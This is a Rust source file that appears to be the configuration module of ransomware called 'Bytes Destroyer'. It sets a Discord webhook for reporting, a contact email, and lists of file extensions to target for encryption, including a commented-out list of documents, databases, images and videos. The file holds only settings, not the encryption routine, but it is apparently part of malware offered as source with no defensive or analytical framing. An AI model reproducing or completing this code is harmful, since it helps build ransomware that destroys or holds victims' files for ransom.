pub fn webhook_url() -> String {
    option_env!("DISCORD_WEBHOOK").unwrap_or("").to_string()
}

pub fn program_name() -> &'static str {
    match option_env!("NAME") {
        Some(v) => v,
        None => "Bytes Destroyer",
    }
}

pub fn contact_email() -> &'static str {
    match option_env!("EMAIL") {
        Some(v) => v,
        None => "example@example.com",
    }
}


pub fn white_list() -> Vec<String> {
    vec![
        "*.audit"
    ]
    .into_iter()
    .map(String::from)
    .collect()
}

// pub fn white_list() -> Vec<String> {
//     vec![
//         "*.docx", "*.xlsx", "*.pdf", "*.sql", "*.jpg", "*.png", "*.txt", "*.log", "*.csv", "*.doc",
//         "*.mp4", "*.mkv", "*.mov", "*.avi", "*.wmv", "*.webm", "*.webp", "*.svg",
//     ]
//     .into_iter()
//     .map(String::from)
//     .collect()
// }

pub fn encrypt_all() -> Vec<String> {
    vec![".txt", ".log", ".csv"]
        .into_iter()
        .map(String::from)
        .collect()
}
